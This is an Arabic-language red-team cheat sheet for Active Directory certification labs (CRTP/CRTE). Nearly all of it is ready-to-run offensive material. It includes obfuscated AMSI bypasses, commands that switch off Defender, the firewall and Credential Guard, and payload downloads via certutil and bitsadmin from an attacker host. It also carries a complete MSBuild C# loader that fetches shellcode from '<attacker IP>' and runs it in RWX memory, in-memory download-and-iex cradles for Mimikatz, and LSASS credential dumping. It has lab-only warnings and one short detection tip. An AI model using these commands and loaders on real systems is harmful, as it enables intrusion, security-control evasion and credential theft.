# 🧰 Active Directory – Operational Tips & Toolkit

> 📝 نوتة الحاجات العملية اللي بتستخدمها طول الوقت في CRTP / CRTE: تحميل الأدوات بـ OPSEC، نقلها بين الأجهزة، الـ pivoting عبر الفايروول، التحويلات (hash / ccache / base64)، والتعامل مع الحمايات (AMSI / Defender / WDAC / Credential Guard / EDR)، وتجميعات credentials سريعة.
>
> ⚠️ **تحذير:** الأوامر اللي بتعطّل الحمايات (Defender / Credential Guard / Firewall) و الـ AMSI bypass **بتتكتب في الـ event log وبتضعف الجهاز**. استخدمها في بيئة اللاب أو اختبار مصرّح بيه بس، وافهم إنها **صاخبة** (🔴). الـ placeholders زي `<AES256 key>` و `<password>` و `<attacker IP>` بدّلها بقيمك.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / SIEM / EDR) |

---

# 1️⃣ تحميل الأدوات (Loading)

[![GitHub](https://img.shields.io/badge/GitHub-OmerYa%2FInvisi--Shell-181717?logo=github)](https://github.com/OmerYa/Invisi-Shell)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

```powershell
# InviShell (Invisi-Shell) – بيعطّل الـ ScriptBlock/Module logging و AMSI للجلسة دي بس
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat        # من غير أدمن
C:\AD\Tools\InviShell\RunWithPathAsAdmin.bat             # بأدمن

# AD Module (مايحتاجش يتسطّب – DLL بس)
Import-Module C:\AD\Tools\ADModule\ActiveDirectory\ActiveDirectory.psd1

# PowerView
. C:\AD\Tools\PowerView.ps1
```

📌 **الشرح:** افتح **InviShell الأول** وبعدين حمّل PowerView جواه ← الـ logging بيبقى معطّل للجلسة. استخدم **session منفصلة** للـ AD Module عن PowerView عشان تفضل أهدى.

```powershell
# نسخ InviShell لجهاز تاني (الـ DLL + الـ bat)
echo F | xcopy C:\AD\Tools\InviShell\InShellProf.dll \\SYS-DC.techsys.corp\C$\Users\Public\Downloads\InShellProf.dll /Y
echo F | xcopy C:\AD\Tools\InviShell\RunWithPathAsAdmin.bat \\SYS-DC.techsys.corp\C$\Users\Public\Downloads\RunWithPathAsAdmin.bat /Y
```

🕵️ **OPSEC:** 🟢 InviShell أهدى طريقة لتشغيل PowerShell tooling. نسخ ملفات عبر `C$` = 🟡 (Event 5145).

---

# 2️⃣ نقل الأدوات (Tool Transfer)

```powershell
# من جهازك الحالي لجهاز تاني (SMB)
echo F | xcopy C:\AD\Tools\Loader.exe \\SYS-DC\C$\Users\Public\Loader.exe /Y

# بـ credentials محلية لجهاز تاني (mount ← copy ← unmount)
net use x: \\us-mailmgmt\C$\Users\Public /user:us-mailmgmt\Administrator <password>
echo F | xcopy C:\AD\Tools\Loader.exe x:\Loader.exe
net use x: /d

# من ويب سيرفر بتاعك (HTTP)
bitsadmin /transfer job /priority normal http://<attacker IP>:8080/Loader.exe C:\Users\Public\Loader.exe
certutil -urlcache -f http://<attacker IP>:8080/Loader.exe C:\Users\Public\Loader.exe
```

📌 **الشرح:** `bitsadmin` بيستخدم خدمة BITS (أهدى شوية)، و `certutil -urlcache` معروف وبيتكشف بسهولة. `net use` بالـ creds المحلية بيفيد لما مفيش trust أو عايز حساب local admin على جهاز معيّن.

🕵️ **OPSEC:** 🔴 `certutil` من أكتر الحاجات اللي بتترصد. 🟡 `bitsadmin`. فضّل SMB copy داخلي.

---

# 3️⃣ Pivoting عبر الفايروول (portproxy)

```powershell
# افتح port محلي بيوصّل لخدمة جوه الشبكة (listen 8080 → forward لـ target:80)
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<internal target IP>

# شوف كل الـ port proxies
netsh interface portproxy show all

# امسح لما تخلص
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

📌 **الشرح:** بتخلّي الجهاز اللي إنت عليه **relay**: أي حد يكلّم `listenport` بتاعه بيتوصّل لـ `connectaddress:connectport`. بيفيد عشان تعدّي من جهاز متاح لخدمة داخلية مش واصلها، أو عشان tooling على جهاز يكلّم ويب سيرفر بتاعك عبر `127.0.0.1`.

🕵️ **OPSEC:** 🟡 بيعدّل إعدادات الشبكة على الجهاز، ومحتاج أدمن. امسح الـ rule بعد ما تخلص.

---

# 4️⃣ تجميل الجلسة (Session Cosmetics)

```powershell
# غيّر عنوان نافذة PowerShell
$host.ui.RawUI.WindowTitle = "NAME"
$host.ui.RawUI.WindowTitle = "$env:computername $env:username"   # مفيد تعرف إنت فين

# غيّر عنوان نافذة cmd
title NAME
```

📌 **الشرح:** مش تقنية هجوم، بس بيساعدك متلغبطش بين كذا session مفتوحة لأجهزة/يوزرز مختلفين.

---

# 5️⃣ التحويلات والترميز (Conversions & Encoding)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fkekeo-181717?logo=github)](https://github.com/gentilkiwi/kekeo)
[![GitHub](https://img.shields.io/badge/GitHub-skelsec%2Fminikerberos-181717?logo=github)](https://github.com/skelsec/minikerberos)

```powershell
# باسورد → hash (NTLM / AES) بـ Rubeus
Rubeus.exe hash /password:<password> /user:<DOMAIN\USER> /domain:<FULL.DOMAIN>

# حمل credentials يوزر في متغيّر (عشان -Credential)
$SecPassword = ConvertTo-SecureString '<password>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('essos\missandei', $SecPassword)

# ccache (Linux/impacket) → kirbi (Windows/Rubeus)
kekeo.exe "misc::convert kirbi C:\path\ticket.ccache" "exit"
Minikerberos-ccache2kirbi.exe <user>@<DOMAIN>.ccache .

# رمّز محتوى ملف لـ Base64 (Unicode – جاهز لـ -EncodedCommand أو download cradle)
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes((Get-Content "C:\AD\Tools\script.ps1" -Raw)))

# حوّل ملف لـ ASCII (بيصلّح مشاكل الـ encoding في قوائم السيرفرات)
Get-Content InputFile | Set-Content -Encoding ascii OutputFile

# فك ضغط ZIP من سطر الأوامر (من غير أدوات)
tar -xf file.zip
```

📌 **الشرح:** `Rubeus hash` بيطلّعلك الـ NTLM و AES128 و AES256 من الباسورد عشان تعمل OPtH بـ AES (أهدى من RC4). تحويل الـ ccache ↔ kirbi بيفيد لما تبدّل بين أدوات Linux (impacket / certipy) وأدوات Windows (Rubeus / Mimikatz).

---

# 6️⃣ التعامل مع الحمايات (AMSI / AV / WDAC / Credential Guard / EDR)

> 🔴 **كل القسم ده صاخب.** الأوامر اللي بتعطّل حماية بتترصد بوضوح. موجودة هنا للمعرفة وبيئة اللاب.

## 6.1 AMSI Bypass

[![GitHub](https://img.shields.io/badge/GitHub-senzee1984%2FAmsi__Bypass__In__2023-181717?logo=github)](https://github.com/senzee1984/Amsi_Bypass_In_2023)

```powershell
# (أ) obfuscated – بيضبط amsiInitFailed = true
S`eT-It`em ( 'V'+'aR' + 'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( [TYpE]( "{1}{0}"-F'F','rE' ) ) ; ( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL )."A`ss`Embly"."GET`TY`Pe"(( "{6}{3}{1}{4}{2}{0}{5}" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) )."g`etf`iElD"( ( "{0}{2}{1}" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( "{2}{4}{0}{1}{3}" -f ('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' ))."sE`T`VaLUE"( ${n`ULl},${t`RuE} )

# (ب) Base64 – بيدوّر على AmsiUtils / amsiInitFailed مرمّزين
[Ref].Assembly.GetType('System'+'.Management.Automation.'+$([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('QQBtAHMAaQBVAHQAaQBsAHMA')))).GetField($([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('YQBtAHMAaQBJAG4AaQB0AEYAYQBpAGwAZQBkAA=='))),'NonPublic,Static').SetValue($null,$true)

# (ج) Memory patch – بيكتب فوق الـ amsiContext (بيدوّر على *iUtils / *Context)
$a=[Ref].Assembly.GetTypes();Foreach($b in $a){if($b.Name -like "*iUtils"){$c=$b}};$d=$c.GetFields('NonPublic,Static');Foreach($e in $d){if($e.Name -like "*Context"){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)

# AMSI bypass جوه session بعيدة (Invoke-Command)
Invoke-Command -Scriptblock {<AMSI bypass من فوق>} -Session $sess
```

📌 **الشرح:** كل دي بتوقّف الـ AMSI من فحص اللي بعده في **نفس الـ process**. الـ (أ) و (ب) بيضبطوا `amsiInitFailed`، والـ (ج) بيعمل patch للذاكرة. مايكروسوفت بتحدّث التواقيع، فأي واحدة ممكن تتكشف ← جرّب التانية أو استخدم InviShell بدالهم.

🕵️ **OPSEC:** 🔴 تواقيع معروفة؛ بعضها بيترصد قبل ما يتنفّذ. InviShell أهدى.

## 6.2 تعطيل Defender / Firewall

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableBehaviorMonitoring $true
netsh advfirewall set allprofiles state off
Set-ExecutionPolicy Unrestricted -Force
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f
```

📌 **الشرح:** بتقفل الـ real-time protection والـ firewall. محتاجة أدمن، و **Tamper Protection** (لو مفعّل) بيمنع `Set-MpPreference`. `Set-ExecutionPolicy` مش حماية حقيقية (سهل تتعدّى) بس بتسهّل تشغيل scripts.

🕵️ **OPSEC:** 🔴 Event 5001 (Defender اتقفل)، وتغييرات الـ firewall بتتسجّل. MDE بيرصد tampering.

## 6.3 Credential Guard

```powershell
# 1) شغّال؟  (SecurityServicesRunning فيه 1 = Credential Guard)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
# {1} = شغّال   |   {0} = مقفول

# 2) مقفول بـ UEFI lock؟  (LsaCfgFlags = 2 يعني شغّال من غير UEFI lock ← ينفع يتقفل)
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags

# 3) اقفله (محتاج reboot)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v LsaCfgFlags /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard" /v LsaCfgFlags /t REG_DWORD /d 0 /f
shutdown /r /t 0
```

📌 **الشرح:** Credential Guard بيعزل الـ LSASS secrets في VBS فمتقدرش تعمل `sekurlsa::logonpasswords`. لو `LsaCfgFlags = 2` (من غير UEFI lock) تقدر تقفله بالـ registry + reboot، وبعد الـ reboot الـ credentials هتبقى في الذاكرة تاني. لو UEFI lock، مينفعش من الـ registry بس. **حتى مع Credential Guard** تقدر تاخد **service tickets** (`sekurlsa::ekeys` / Kerberos) — بص على قسم Lateral Movement.

🕵️ **OPSEC:** 🔴 reboot على DC/سيرفر = حاجة واضحة جدًا.

## 6.4 WDAC (Windows Defender Application Control)

```powershell
# 1) مفعّل؟  (UsermodeCodeIntegrityPolicyEnforcementStatus: 2 = enforced, 0 = off)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).UsermodeCodeIntegrityPolicyEnforcementStatus

# 2) السياسات بتتخزّن هنا
#    C:\Windows\System32\CodeIntegrity
#    C:\Windows\System32\CodeIntegrity\CiPolicies\Active

# 3) حوّل الـ .bin لـ XML عشان تقرا الـ rules وتدوّر على "Allow" (CIPolicyParser.ps1)
ConvertFrom-CIPolicy -BinaryFilePath DG.bin.p7 -XmlFilePath policy.xml
```

📌 **الشرح:** WDAC بيحدّد أنهي executables/scripts مسموح تشتغل. لو قريت السياسة ولقيت مسارات أو ناشرين **Allowed**، تقدر تشغّل أدواتك من المسارات دي أو موقّعة بالناشرين دول (LOLBAS، أو مجلدات زي `C:\Windows\Tasks`). الـ enforcement (2) مقابل audit (غير كده).

🕵️ **OPSEC:** 🟡 قراءة السياسات enumeration هادية؛ تشغيل اللي متمنوع هو اللي بيترصد.

## 6.5 فحص الـ EDR

[![GitHub](https://img.shields.io/badge/GitHub-PwnDexter%2FInvoke--EDRChecker-181717?logo=github)](https://github.com/PwnDexter/Invoke-EDRChecker)

```powershell
Invoke-EDRChecker                                   # الجهاز الحالي
Invoke-EDRChecker -Remote -ComputerName <Computer>  # جهاز عن بُعد
```

📌 **الشرح:** بيدوّر على processes / services / DLLs / drivers معروفة لمنتجات EDR/AV عشان تعرف إنت قدّام إيه **قبل** ما تشغّل أدواتك.

🕵️ **OPSEC:** 🟢 recon محلي، بس بيقرا حاجات كتير.

## 6.6 Masquerading و Shellcode

[![GitHub](https://img.shields.io/badge/GitHub-electron%2Frcedit-181717?logo=github)](https://github.com/electron/rcedit)
[![GitHub](https://img.shields.io/badge/GitHub-TheWover%2Fdonut-181717?logo=github)](https://github.com/TheWover/donut)

```powershell
# غيّر الـ metadata (ProductName / FileDescription...) لأداتك عشان تبان legit
rcedit-x64.exe payload.exe --set-version-string "ProductName" "<product name>"

# حوّل EXE/DLL لـ shellcode (donut) عشان تحقنه في الذاكرة من غير ما تنزّل ملف
donut.exe -f 1 -p "<args>" -i executable.exe -o out.bin
# مثال: donut.exe -f 1 -p "-sc -f --write nano.dmp" -i nanodump.x64.exe -o nano.bin
```

📌 **الشرح:** `rcedit` بيعدّل خصائص الملف عشان يبان برنامج عادي. `donut` بيطلّع shellcode من executable عشان الـ in-memory execution (loaders / injection) من غير ما تكتب الـ EXE على القرص.

🕵️ **OPSEC:** 🔴 تقنيات evasion؛ EDR الحديث بيرصد الحقن والـ unsigned modules.

## 6.7 تخطّي AppLocker / Application Whitelisting

[![GitHub](https://img.shields.io/badge/GitHub-api0cradle%2FUltimateAppLockerByPassList-181717?logo=github)](https://github.com/api0cradle/UltimateAppLockerByPassList)
[![GitHub](https://img.shields.io/badge/GitHub-o1mate%2FAppLocker--Bypass-181717?logo=github)](https://github.com/o1mate/AppLocker-Bypass)

📌 **الفكرة:** AppLocker (و WDAC) بيمنعوا تشغيل executables/scripts مش معتمدين. التخطّي = تشغّل الكود من خلال **binary موقّع من مايكروسوفت (LOLBAS)** مسموح بيه أصلًا، فمايتفحصش كـ EXE/DLL بتاعك. أشهر طريقة = **MSBuild**: بيكمبايل ويشغّل C# **inline** من ملف `.csproj` من غير ما ينزّل EXE على القرص (MITRE **T1127.001**).

### MSBuild inline task (الـ `Bypass.csproj` بتاع الإكزام)

```xml
<!-- يتشغّل بـ:  C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe Bypass.csproj
     بدّل PayloadUrl بالـ shellcode URL بتاعك (مثلًا من Metasploit / Cobalt Strike / donut) -->
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="MSBuild">
    <MSBuildTest/>
  </Target>

  <UsingTask TaskName="MSBuildTest"
             TaskFactory="CodeTaskFactory"
             AssemblyFile="C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <ParameterGroup />
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
        using System;
        using System.Net;
        using System.Runtime.InteropServices;
        using Microsoft.Build.Framework;
        using Microsoft.Build.Utilities;

        public class MSBuildTest : Task, ITask
        {
            private const string PayloadUrl = "http://<attacker IP>:80/download/file.bin";

            public override bool Execute()
            {
                try
                {
                    Log.LogMessage(MessageImportance.High, "[*] Downloading payload from " + PayloadUrl);

                    byte[] shellcode;
                    using (var client = new WebClient())
                    {
                        shellcode = client.DownloadData(PayloadUrl);
                    }

                    Log.LogMessage(MessageImportance.High, "[*] Payload size: " + shellcode.Length + " bytes");

                    IntPtr hKernel = LoadLibrary("kernel32.dll");
                    if (hKernel == IntPtr.Zero) { Log.LogError("[-] LoadLibrary failed"); return false; }

                    IntPtr pVirtualAlloc  = GetProcAddress(hKernel, "VirtualAlloc");
                    IntPtr pCreateThread  = GetProcAddress(hKernel, "CreateThread");
                    IntPtr pWaitForSingle = GetProcAddress(hKernel, "WaitForSingleObject");

                    if (pVirtualAlloc == IntPtr.Zero || pCreateThread == IntPtr.Zero || pWaitForSingle == IntPtr.Zero)
                    {
                        Log.LogError("[-] Failed to resolve API addresses");
                        return false;
                    }

                    var VirtualAlloc = Marshal.GetDelegateForFunctionPointer<AllocateVirtualMemoryDelegate>(pVirtualAlloc);
                    var CreateThread = Marshal.GetDelegateForFunctionPointer<CreateThreadDelegate>(pCreateThread);
                    var WaitForSingleObject = Marshal.GetDelegateForFunctionPointer<WaitForSingleObjectDelegate>(pWaitForSingle);

                    IntPtr hMemory = VirtualAlloc(
                        IntPtr.Zero,
                        (uint)shellcode.Length,
                        0x00001000 | 0x00002000,   // MEM_COMMIT | MEM_RESERVE
                        0x40);                      // PAGE_EXECUTE_READWRITE

                    if (hMemory == IntPtr.Zero) { Log.LogError("[-] VirtualAlloc failed"); return false; }

                    Log.LogMessage(MessageImportance.High, "[*] Memory allocated at 0x" + hMemory.ToString("X"));
                    Marshal.Copy(shellcode, 0, hMemory, shellcode.Length);

                    IntPtr hThread = CreateThread(IntPtr.Zero, 0, hMemory, IntPtr.Zero, 0, IntPtr.Zero);
                    if (hThread == IntPtr.Zero) { Log.LogError("[-] CreateThread failed"); return false; }

                    Log.LogMessage(MessageImportance.High, "[*] Thread started, waiting...");
                    WaitForSingleObject(hThread, 0xFFFFFFFF);   // INFINITE
                    Log.LogMessage(MessageImportance.High, "[+] Thread finished");

                    return true;
                }
                catch (Exception ex)
                {
                    Log.LogError("[-] Exception: " + ex.ToString());
                    return false;
                }
            }

            [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
            private static extern IntPtr LoadLibrary([MarshalAs(UnmanagedType.LPStr)] string lpFileName);

            [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
            private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate IntPtr AllocateVirtualMemoryDelegate(
                IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate IntPtr CreateThreadDelegate(
                IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress,
                IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

            [UnmanagedFunctionPointer(CallingConvention.StdCall)]
            private delegate uint WaitForSingleObjectDelegate(IntPtr hHandle, uint dwMilliseconds);
        }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```

📌 **الشرح:**
- `MSBuild.exe` **موقّع من مايكروسوفت** وفي أغلب الـ AppLocker policies مسموح بيه (مسار Windows) ← بيكمبايل الـ `CodeTaskFactory` C# في الذاكرة ويشغّله ← الكود بتاعك اشتغل **من غير EXE/DLL على القرص**.
- الـ C# نفسه بيعمل **classic shellcode injection**: `VirtualAlloc` بـ RWX (`0x40`) ← `Marshal.Copy` للـ shellcode ← `CreateThread`. الـ shellcode بييجي من ويب سيرفرك (`<attacker IP>`).
- بديل بـ `AddInProcess32` / `InstallUtil` / `regsvr32` / `mshta` — كلها في **UltimateAppLockerByPassList**.

🕵️ **OPSEC:** 🔴 `MSBuild.exe` اللي بيفتح network connection أو بيطلّع child غريب = سلوك مراقَب في أي EDR؛ و RWX allocation + CreateThread من أشهر تواقيع الـ injection.

🛡️ **الكشف:** راقب `MSBuild.exe` اللي اتشغّل من مسار/parent غير معتاد، واللي بيعمل اتصالات شبكة؛ فعّل AppLocker في **Enforce** على الـ DLLs كمان مش الـ EXEs بس؛ و WDAC أصعب في التخطّي من AppLocker.

---

# 7️⃣ تجميع Credentials سريعًا

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

```powershell
# لو الـ AV شغّال ومش عارف تنزّل loader: AMSI bypass → mimikatz في الذاكرة → ekeys
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<attacker IP>:8008/amsibypass.txt',$false);$h.send();iex $h.responseText
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<attacker IP>:8008/Invoke-Mimi.ps1',$false);$h.send();iex $h.responseText
Invoke-Mimi -Command '"sekurlsa::ekeys"'

# SafetyKatz – secrets + elevate
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
```

📌 **الشرح:** الـ flow الأول بيجيب الـ AMSI bypass و mimikatz كـ **text من ويب سيرفر** وينفّذهم في الذاكرة (`iex`) من غير ما يكتب EXE ← بيعدّي الـ AV اللي بيفحص الملفات على القرص. تفاصيل الـ dumping الكاملة (LSASS، comsvcs، ekeys، DCSync، PtH، PtT) في **نوتة Lateral Movement** قسم 5 و 6.

🕵️ **OPSEC:** 🔴 أي لمس للـ LSASS بيترصد (Event 10 / EDR). `lsadump::secrets` محتاج SYSTEM.

---

# 8️⃣ صلاحيات وحسابات

```powershell
# ضيف يوزر دومين لجروب الـ Administrators المحلي
net localgroup Administrators <DOMAIN\username> /add

# ضيف يوزر لجروب دومين
net group "Domain Group" <DomainUser> /add /domain

# فيه certificates في مخزن اليوزر؟
certutil -store My
```

📌 **الشرح:**
- `net localgroup Administrators` بيدّي local admin على الجهاز اللي إنت عليه (مفيد بعد ما تكسب صلاحية).
- 💡 **ملاحظة ACL مهمة:** لو نقلت يوزر لـ **OU** إنت عندك عليها **GenericAll / GenericWrite**، بتورث نفس الصلاحية على اليوزر ده ← تقدر تعمل عليه Shadow Creds / targeted Kerberoast / reset password.

🕵️ **OPSEC:** 🟡 تعديل عضوية الجروبات بيتسجّل (4732 / 4728).

---

# 9️⃣ PowerShell Remoting لـ IP (TrustedHosts)

```powershell
# عشان تعمل PSRemoting لـ IP (مش اسم)، عدّل TrustedHosts
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
Enter-PSSession <IP> -Authentication NegotiateWithImplicitCredential
```

📌 **الشرح:** الـ Kerberos محتاج اسم (SPN)، فلو هتتصل بـ **IP** لازم NTLM/Negotiate ← لازم الهدف يكون في TrustedHosts. بيفيد في الـ PAM trust لما تدخل الـ production بالـ IP.

🕵️ **OPSEC:** 🟡 بتغيّر إعداد على جهازك إنت (مش الهدف).

---

# 🔟 إيجاد ملفات JEA / تذاكر / أدوات

```powershell
# ملفات JEA config (Just Enough Administration) – ممكن فيها endpoints بصلاحيات
Get-ChildItem -Path C:\ -Recurse -Force -Include *.pssc,*.psrc -ErrorAction SilentlyContinue | Select-Object FullName,Length,LastWriteTime
```

📌 **الشرح:** ملفات `.pssc` (session config) و `.psrc` (role capability) بتعرّف الـ JEA endpoints؛ قراءتها بتوريك أنهي commands/roles متاحة وممكن تستغلها للـ escalation.

---

# 📚 مراجع وأدوات التخطّي (Bypass Tooling)

> أدوات متخصّصة بتتحدّث باستمرار — التفاصيل العملية للـ LSASS dumping تحت الحماية (PPL / Credential Guard / MDI) في نوتة **Lateral Movement** قسم 5.

- **AppLocker / WDAC:** [UltimateAppLockerByPassList](https://github.com/api0cradle/UltimateAppLockerByPassList) · [AppLocker-Bypass](https://github.com/o1mate/AppLocker-Bypass)
- **PPL (Protected Process Light):** [PPLBlade](https://github.com/tastypepperoni/PPLBlade) · [PPLwindow](https://github.com/R41N3RZUF477/PPLwindow) · [WSASS](https://github.com/TwoSevenOneT/WSASS) · [Unit42 – Bypassing PPL](https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/)
- **Credential Guard:** [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) · [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard)
- **LSASS dump / injection:** [nanodump](https://github.com/fortra/nanodump) · [donut](https://github.com/TheWover/donut)
- **Browser credentials:** [HackBrowserData](https://github.com/moonD4rk/HackBrowserData)
- **EDR recon:** [Invoke-EDRChecker](https://github.com/PwnDexter/Invoke-EDRChecker)

